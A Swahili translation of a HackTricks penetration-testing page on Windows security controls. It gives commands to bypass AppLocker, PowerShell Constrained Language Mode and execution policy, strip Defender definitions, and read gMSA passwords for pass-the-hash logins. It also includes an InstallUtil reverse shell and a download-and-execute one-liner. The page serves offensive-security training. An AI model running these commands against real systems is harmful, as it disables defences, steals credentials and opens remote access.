# <span class="translation-source-anchor" id="windows-security-controls"></span>Vidhibiti vya Usalama vya Windows

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Sera ya AppLocker

Orodha ya kuruhusu programu ni orodha ya programu au faili zinazotekelezeka zilizoidhinishwa, zinazoruhusiwa kuwepo na kuendeshwa kwenye mfumo. Lengo ni kulinda mazingira dhidi ya programu hasidi na programu zisizoidhinishwa ambazo haziendani na mahitaji mahususi ya biashara ya shirika.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) ni **suluhisho la Microsoft la kuweka programu kwenye orodha ya kuruhusiwa** na huwapa wasimamizi wa mfumo udhibiti juu ya **programu na faili ambazo watumiaji wanaweza kuendesha**. Hutoa **udhibiti wa kina** juu ya faili zinazotekelezeka, hati, faili za kisakinishi cha Windows, DLL, programu zilizofungashwa na visakinishi vya programu zilizofungashwa.\
Ni jambo la kawaida kwa mashirika **kuzuia cmd.exe na PowerShell.exe** pamoja na ufikiaji wa kuandika kwenye saraka fulani, **lakini yote haya yanaweza kukwepwa**.

### <span class="translation-source-anchor" id="check"></span>Ukaguzi

Angalia faili/viendelezi vilivyo kwenye orodha ya kuzuia/kuruhusu:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

Njia hii ya sajili ina usanidi na sera zinazotumiwa na AppLocker, hivyo inatoa njia ya kukagua seti ya sasa ya kanuni zinazotekelezwa kwenye mfumo:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Kukwepa

- **Folda zinazoweza kuandikiwa** zinazofaa kwa kukwepa Sera ya AppLocker: Ikiwa AppLocker inaruhusu kutekeleza chochote ndani ya `C:\Windows\System32` au `C:\Windows`, kuna **folda zinazoweza kuandikiwa** unazoweza kutumia **kukwepa hili**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Binari za [**"LOLBAS"**](https://lolbas-project.github.io/) ambazo **huaminiwa** mara nyingi pia zinaweza kusaidia kukwepa AppLocker.
- **Kanuni zilizoandikwa vibaya pia zinaweza kukwepwa**
  - Kwa mfano, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, unaweza kuunda **folda inayoitwa `allowed`** popote pale na itaruhusiwa.
  - Mashirika pia mara nyingi hulenga **kuzuia faili inayotekelezeka ya `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, lakini husahau **maeneo mengine** ya [**faili zinazotekelezeka za PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), kama vile `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` au `PowerShell_ISE.exe`.
- **Utekelezaji wa sheria za DLL huwashwa mara chache sana** kwa sababu ya mzigo wa ziada unaoweza kuuweka kwenye mfumo, na kiasi cha majaribio kinachohitajika ili kuhakikisha kuwa hakuna kitu kitakachoharibika. Kwa hiyo kutumia **DLL kama milango ya nyuma kutasaidia kukwepa AppLocker**.
- Unaweza kutumia [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) au [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ili **kutekeleza msimbo wa Powershell** katika mchakato wowote na kukwepa AppLocker. Kwa maelezo zaidi angalia: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Hifadhi ya Vitambulisho

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Kidhibiti cha Akaunti za Usalama (SAM)

Vitambulisho vya ndani vipo kwenye faili hii; manenosiri yamefanywa heshi.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Mamlaka ya Usalama ya Ndani (LSA) - LSASS

**Vitambulisho** (vilivyohashwa) **huhifadhiwa** kwenye **kumbukumbu** ya mfumo huu mdogo kwa sababu za Kuingia Mara Moja (SSO).\
**LSA** husimamia **sera ya usalama** ya ndani (sera ya nenosiri, ruhusa za watumiaji...), **uthibitishaji**, **tokeni za ufikiaji**...\
LSA ndiyo **itakayokagua** vitambulisho vilivyotolewa ndani ya faili la **SAM** (kwa kuingia kwenye akaunti ya ndani) na **kuwasiliana** na **kidhibiti cha kikoa** ili kuthibitisha mtumiaji wa kikoa.

**Vitambulisho** **huhifadhiwa** ndani ya **mchakato wa LSASS**: tiketi za Kerberos, heshi za NT na LM, na manenosiri yanayoweza kusimbuliwa kwa urahisi.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Siri za LSA

LSA inaweza kuhifadhi baadhi ya vitambulisho kwenye diski:

- Nenosiri la akaunti ya kompyuta ya Active Directory (kidhibiti cha kikoa kisichofikika).
- Manenosiri ya akaunti za huduma za Windows
- Manenosiri ya kazi zilizopangwa
- Mengineyo (nenosiri la programu za IIS...)

### NTDS.dit

Hii ni hifadhidata ya Active Directory. Inapatikana kwenye Vidhibiti vya Kikoa pekee.

## Defender

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) ni programu ya kuzuia virusi inayopatikana katika Windows 10 na Windows 11, na katika matoleo ya Windows Server. **Huzuia** zana za kawaida za pentesting kama vile **`WinPEAS`**. Hata hivyo, kuna njia za **kuzikwepa kinga hizi**.

### <span class="translation-source-anchor" id="check-1"></span>Ukaguzi

Ili kuangalia **hali** ya **Defender** , unaweza kutekeleza cmdlet ya PS **`Get-MpComputerStatus`** (angalia thamani ya **`RealTimeProtectionEnabled`** ili kujua kama inatumika):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Ili kuiorodhesha, unaweza pia kutekeleza:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Mfumo wa Faili Uliosimbwa kwa Njia Fiche (EFS)

EFS hulinda faili kwa njia ya usimbaji fiche, kwa kutumia **ufunguo wa ulinganifu** unaojulikana kama **Ufunguo wa Usimbaji Fiche wa Faili (FEK)**. Ufunguo huu husimbwa kwa kutumia **ufunguo wa umma** wa mtumiaji na kuhifadhiwa ndani ya **mtiririko mbadala wa data** wa $EFS wa faili lililosimbwa kwa njia fiche. Usimbuaji unapohitajika, **ufunguo binafsi** unaolingana na cheti cha kidijitali cha mtumiaji hutumiwa kusimbua FEK kutoka kwenye mtiririko wa $EFS. Maelezo zaidi yanapatikana [hapa](https://en.wikipedia.org/wiki/Encrypting_File_System).

**Matukio ya usimbuaji bila mtumiaji kuanzisha** ni pamoja na:

- Faili au folda zinapohamishwa kwenye mfumo wa faili usiotumia EFS, kama vile [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), hufichuliwa kiotomatiki.
- Faili zilizosimbwa kwa njia fiche zinazotumwa kupitia mtandao kwa kutumia itifaki ya SMB/CIFS hufichuliwa kabla ya kutumwa.

Mbinu hii ya usimbaji fiche humwezesha mmiliki **kufikia faili kwa uwazi** . Hata hivyo, kubadilisha tu nenosiri la mmiliki na kuingia hakutawezesha kufichua faili.

**Mambo muhimu ya kukumbuka**:

- EFS hutumia FEK ya ulinganifu, iliyosimbwa kwa kutumia ufunguo wa umma wa mtumiaji.
- Ufunguo binafsi wa mtumiaji hutumika kufichua FEK.
- Kufichua faili kiotomatiki hutokea katika hali mahususi, kama vile kunakili kwenye FAT32 au kutuma kupitia mtandao.
- Mmiliki anaweza kufikia faili zilizosimbwa kwa njia fiche bila hatua za ziada.

### <span class="translation-source-anchor" id="check-efs-info"></span>Angalia maelezo ya EFS

Angalia kama **mtumiaji** **ametumia** **huduma hii** kwa kuangalia kama njia hii ipo:`C:\users\<username>\appdata\roaming\Microsoft\Protect`

Angalia **nani** ana **ruhusa ya kufikia** faili kwa kutumia cipher /c \<file>\
Unaweza pia kutumia `cipher /e` na `cipher /d` ndani ya folda ili **kusimba kwa njia fiche** na **kufichua** faili zote

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Kufichua faili za EFS

#### <span class="translation-source-anchor" id="being-authority-system"></span>Kuwa Mamlaka ya Mfumo

Njia hii inahitaji **mtumiaji mwathiriwa** awe **anaendesha** **mchakato** ndani ya seva pangishi. Ikiwa ndivyo ilivyo, ukitumia vipindi vya `meterpreter` unaweza kujifanya kuwa tokeni ya mchakato wa mtumiaji (`impersonate_token` kutoka `incognito`). Au unaweza tu `migrate` kwenye mchakato wa mtumiaji.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Kujua nenosiri la mtumiaji

Mimikatz inaeleza jinsi ya kuleta nyenzo za cheti/ufunguo binafsi za mtumiaji na kufichua faili zinazolindwa na EFS ikiwa nenosiri linajulikana.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Akaunti za Huduma Zinazosimamiwa na Kikundi (gMSA)

Microsoft ilibuni **Akaunti za Huduma Zinazosimamiwa na Kikundi (gMSA)** ili kurahisisha usimamizi wa akaunti za huduma katika miundombinu ya TEHAMA. Tofauti na akaunti za huduma za kawaida ambazo mara nyingi huwa na mpangilio wa "**Nenosiri haliishi muda wake kamwe**", gMSA hutoa suluhisho salama zaidi na rahisi kusimamia:

- **Usimamizi wa Nenosiri Kiotomatiki**: gMSA hutumia nenosiri changamano lenye herufi 240, ambalo hubadilika kiotomatiki kulingana na sera ya kikoa au kompyuta. Mchakato huu hushughulikiwa na Huduma ya Usambazaji wa Ufunguo (KDC) ya Microsoft, hivyo kuondoa hitaji la kusasisha nenosiri mwenyewe.
- **Usalama Ulioimarishwa**: Akaunti hizi haziathiriwi na kufungiwa na haziwezi kutumika kuingia kwa njia shirikishi, jambo linaloimarisha usalama wake.
- **Usaidizi wa Seva Pangishi Nyingi**: gMSA zinaweza kushirikiwa kwenye seva pangishi nyingi, na kuzifanya zifae kwa huduma zinazoendeshwa kwenye seva nyingi.
- **Uwezo wa Kazi Zilizopangwa**: Tofauti na akaunti za huduma zinazodhibitiwa, gMSA zinaweza kuendesha kazi zilizopangwa.
- **Udhibiti Rahisi wa SPN**: Mfumo husasisha kiotomatiki Jina la Msingi la Huduma (SPN) kunapokuwa na mabadiliko kwenye maelezo ya sAMaccount au jina la DNS la kompyuta, hivyo kurahisisha udhibiti wa SPN.

Manenosiri ya gMSA huhifadhiwa katika sifa ya LDAP _**msDS-ManagedPassword**_ na huwekwa upya kiotomatiki kila baada ya siku 30 na Vidhibiti vya Kikoa (DC). Nenosiri hili, blob ya data iliyosimbwa kwa njia fiche inayojulikana kama [MSDS-MANAGEDPASSWORD_BLOB](https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e), linaweza tu kupatikana na wasimamizi walioidhinishwa na seva ambazo gMSA zimesakinishwa, hivyo kuhakikisha mazingira salama. Ili kufikia maelezo haya, muunganisho salama kama LDAPS unahitajika, au muunganisho lazima uthibitishwe kwa kutumia 'Sealing & Secure'.

![Kuelekeza upya uthibitishaji wa NTLM ili kupata nenosiri la gMSA](../../images/asd1.png)<sup>[[1]](#references)</sup>

Unaweza kusoma nenosiri hili kwa kutumia [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader):<sup>[[2]](#references)</sup>

```
/GMSAPasswordReader --AccountName jkohler
```

[**Pata maelezo zaidi katika utafiti asilia uliohifadhiwa kwenye kumbukumbu**](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/).<sup>[[1]](#references)</sup>

Utafiti huohuo unaeleza jinsi **shambulio la relay la NTLM** linavyoweza kupata **nenosiri la gMSA** wakati akaunti iliyorelayiwa imeidhinishwa kusoma `msDS-ManagedPassword`.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-acl-chaining-to-read-gmsa-managed-password-genericall---readgmsapassword"></span>Kutumia vibaya uunganishaji wa ACL kusoma nenosiri linalodhibitiwa la gMSA (GenericAll -> ReadGMSAPassword)

Katika mazingira mengi, watumiaji wenye mapendeleo ya chini wanaweza kufikia siri za gMSA bila kuhatarisha DC kwa kutumia vibaya ACL za objekti zilizosanidiwa vibaya:<sup>[[3]](#references)</sup>

- Kundi unaloweza kudhibiti (kwa mfano, kupitia GenericAll/GenericWrite) limepewa ruhusa ya `ReadGMSAPassword` kwa gMSA.
- Kwa kujiongeza kwenye kundi hilo, unarithi haki ya kusoma blob ya `msDS-ManagedPassword` ya gMSA kupitia LDAP na kupata kitambulisho cha NTLM kinachoweza kutumika.

Mtiririko wa kawaida wa kazi:

1) Gundua njia hiyo kwa kutumia BloodHound na uweke alama ya Owned kwa akaunti zako za kuanzia. Tafuta miunganisho kama hii:
   - GroupA UdhibitiKamili -> GroupB; GroupB KusomaNenosiriLaGMSA -> gMSA

2) Jiongeze kwenye kundi la kati unalolidhibiti (mfano ukitumia bloodyAD):

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) Soma nenosiri linalodhibitiwa la gMSA kupitia LDAP na upate heshi ya NTLM. NetExec hufanya kiotomatiki uchimbaji wa `msDS-ManagedPassword` na ubadilishaji wake kuwa NTLM:

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) Thibitisha utambulisho kama gMSA kwa kutumia heshi ya NTLM (hakuna haja ya maandishi wazi). Ikiwa akaunti iko kwenye Remote Management Users, WinRM itafanya kazi moja kwa moja:

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- Usomaji wa `msDS-ManagedPassword` kupitia LDAP unahitaji sealing (kwa mfano, LDAPS/sign+seal). Zana hushughulikia hili kiotomatiki.
- Mara nyingi gMSA hupewa haki za ndani kama WinRM; thibitisha uanachama wa makundi (kwa mfano, Remote Management Users) ili kupanga uhamaji wa pembeni.
- Ikiwa unahitaji tu blob ili kukokotoa NTLM mwenyewe, angalia muundo wa MSDS-MANAGEDPASSWORD_BLOB.

Njia nyingine ya ACL ni kupewa ruhusa ya kuandika kwenye objekti ya gMSA yenyewe. `msDS-GroupMSAMembership` ni kifafanuzi cha usalama kinachotumiwa kuamua ni akaunti zipi zinaweza kupata nenosiri linalodhibitiwa. GUID ya schema yake ni `888eedd6-ce04-df40-b462-b8a50e41ba38`. ACE halisi ya `WriteProperty` kwenye sifa hiyo kwa ajili ya kikundi unachokidhibiti inaweza kuwa njia ya kubadilisha orodha ya wasomaji; ni tofauti na kuwa tayari umeorodheshwa kama msomaji. Thibitisha DACL nzima, ACE za kukataa na zilizorithiwa, pamoja na ruhusa zinazotumika, kabla ya kuchukulia njia hiyo kuwa inaweza kutumika. Uanachama mpya wa kikundi pia unahitaji tokeni/kikao kilichosasishwa kabla ya kujaribu kusoma nenosiri.<sup>[[7]](#references)</sup>



## LAPS

**Suluhisho la Nenosiri la Msimamizi wa Kienyeji (LAPS)**, linaloweza kupakuliwa kutoka [Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899), huwezesha usimamizi wa nywila za Msimamizi wa kienyeji. Nenosiri hizi, ambazo **hutengenezwa nasibu**, ni za kipekee na **hubadilishwa mara kwa mara**, huhifadhiwa katikati kwenye Active Directory. Ufikiaji wa nenosiri hizi huzuiwa kwa kutumia ACL kwa watumiaji walioidhinishwa. Ruhusa za kutosha zinapotolewa, uwezo wa kusoma nywila za msimamizi wa kienyeji hutolewa.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Hali ya Lugha yenye Vizuizi ya PS

PowerShell [**Hali ya Lugha yenye Vizuizi**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **huzuia vipengele vingi** vinavyohitajika ili kutumia PowerShell ipasavyo, kama vile kuzuia vipengee vya COM, kuruhusu aina za .NET zilizoidhinishwa pekee, mtiririko wa kazi unaotegemea XAML, madarasa ya PowerShell na mengineyo.

### <span class="translation-source-anchor" id="check-2"></span>**Angalia**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Kukwepa

```bash
#Easy bypass
Powershell -version 2
```

Katika matoleo ya sasa ya Windows, mbinu hiyo ya kukwepa haifanyi kazi tena, lakini unaweza kutumia [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Ili kuikusanya, huenda ukahitaji** **** _**Kuongeza Rejeleo**_ -> _Vinjari_ ->_Vinjari_ -> ongeza `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` na **ubadilishe mradi utumie .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Kukwepa moja kwa moja:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Ganda la kinyume:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Unaweza kutumia [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) au [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ili **kutekeleza msimbo wa Powershell** katika mchakato wowote na kukwepa hali yenye vizuizi. Kwa maelezo zaidi angalia: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Sera ya Utekelezaji ya PS

Kwa chaguomsingi, imewekwa kuwa **imezuiwa.** Njia kuu za kukwepa sera hii:

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Mengi zaidi yanapatikana [hapa](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Kiolesura cha Mtoa Huduma wa Usaidizi wa Usalama (SSPI)

Ni API inayoweza kutumiwa kuthibitisha watumiaji.

SSPI huchagua itifaki inayofaa ya uthibitishaji kwa mashine mbili zinazowasiliana, na kupendelea Kerberos inapopatikana. Itifaki hizi hutekelezwa na Watoa Huduma za Usaidizi wa Usalama (SSP), ambao husakinishwa kama DLL kwenye Windows; wenzao wote wawili lazima waunge mkono mtoa huduma aliyojadiliwa.

### <span class="translation-source-anchor" id="main-ssps"></span>SSP kuu

- **Kerberos**: Inayopendelewa
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** na **NTLMv2**: Kwa sababu za uoanifu
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: Seva za wavuti na LDAP, nenosiri katika mfumo wa heshi ya MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL na TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: Hutumika kujadiliana kuhusu itifaki ya kutumia (Kerberos au NTLM; Kerberos ndiyo chaguomsingi)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Majadiliano yanaweza kutoa mbinu kadhaa au moja tu.

<a id="uac"></a>

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Udhibiti wa Akaunti za Mtumiaji

[Udhibiti wa Akaunti ya Mtumiaji (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) ni kipengele kinachowezesha **kidokezo cha kutoa idhini kwa shughuli zinazohitaji mamlaka ya juu**.


{{#ref}}
uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kurelay gMSA – cube0x0 (Internet Archive)](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)
- [2] [GMSAPasswordReader](https://github.com/rvazarkar/GMSAPasswordReader)
- [3] [HTB Sendai – 0xdf: gMSA kupitia mnyororo wa ruhusa hadi WinRM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [4] [darthsidious – Kukwepa AppLocker na Hali ya Lugha yenye Vizuizi ya PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [5] [NetSPI – Njia 15 za Kukwepa Sera ya Utekelezaji ya PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [6] [howto ~ kusimbua faili za EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [7] [Microsoft - sifa ya ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)

{{#include ../../banners/hacktricks-training.md}}
